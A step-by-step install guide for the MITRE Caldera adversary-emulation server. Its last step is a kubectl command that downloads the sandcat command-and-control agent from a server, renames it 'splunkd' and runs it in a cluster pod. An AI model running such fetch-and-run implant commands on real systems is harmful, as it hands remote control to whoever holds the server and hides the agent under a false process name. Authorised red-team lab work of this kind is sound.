# Mitre Caldera

## 1. Install System Dependencies
```
sudo apt install -y build-essential libssl-dev zlib1g-dev \  
libncurses5-dev libncursesw5-dev libreadline-dev libsqlite3-dev \  
libffi-dev libbz2-dev liblzma-dev tk-dev wget curl
```
## 2. Install Python 3.11 from Source
```
cd /usr/src  
sudo wget https://www.python.org/ftp/python/3.11.7/Python-3.11.7.tgz  
sudo tar xzf Python-3.11.7.tgz  
cd Python-3.11.7  
sudo ./configure --enable-optimizations  
sudo make -j$(nproc)  
sudo make altinstall
```
## 3. Create Virtual Environment
```
python3.11 -m venv calderavenv  
source calderavenv/bin/activate
```
## 4. Clone Caldera Repository
```
git clone https://github.com/mitre/caldera.git --recursive  
cd caldera/
```
## 5. Install Python Dependencies
```
pip install --upgrade pip setuptools wheel  
pip install -r requirements.txt
```
## 6. Install Go (for Agents)
```
wget https://go.dev/dl/go1.24.0.linux-amd64.tar.gz    
sudo rm -rf /usr/local/go    
sudo tar -C /usr/local -xzf go1.24.0.linux-amd64.tar.gz    
export PATH=$PATH:/usr/local/go/bin  
  
go version
```
## 7. Install Node.js (Frontend Build)
```
curl -o- https://raw.githubusercontent.com/nvm-sh/nvm/v0.39.7/install.sh | bash  
source ~/.bashrc  
  
nvm install 20  
nvm use 20  
nvm alias default 20
```
## 8. Install Frontend Dependencies
```
rm -rf plugins/magma/node_modules  
rm -rf plugins/magma/dist  
rm -rf node_modules  
  
npm install --legacy-peer-deps
```
## 9. Start Caldera Server
```
python3 server.py --insecure --build
```

## 10. Create an agent on a cluster and connect it to caldera
(Alpine does not work propierly, debian is better)
```
kubectl run caldera-agent --image=debian --restart=Never -- sh -c "apt update && apt install -y curl ca-certificates bash && server='http://10.4.41.74:8888'; curl -s -X POST -H 'file:sandcat.go' -H 'platform:linux' \$server/file/download > splunkd && chmod +x splunkd && ./splunkd -server \$server -group red -v"
```

